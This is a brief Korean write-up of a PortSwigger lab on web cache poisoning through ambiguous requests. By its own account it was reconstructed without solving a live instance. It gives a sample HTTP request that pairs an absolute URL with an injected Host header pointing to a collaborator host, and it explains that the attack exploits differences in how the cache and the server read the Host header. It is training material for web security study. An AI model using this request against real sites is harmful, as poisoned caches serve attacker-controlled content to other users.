# 모호한 요청을 이용한 웹 캐시 포이즈닝

- 원문: [Lab](https://portswigger.net/web-security/host-header/exploiting/lab-host-header-web-cache-poisoning-via-ambiguous-requests)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

모호한 요청으로 웹 캐시 포이즈닝.

## 풀이

중복 Host나 절대 URL 등 모호한 요청으로 Host를 주입해 캐시에 반영.

```
GET https://VICTIM/ HTTP/1.1
Host: COLLABORATOR
```

## 포인트

- 캐시/서버의 Host 해석 차이를 악용.
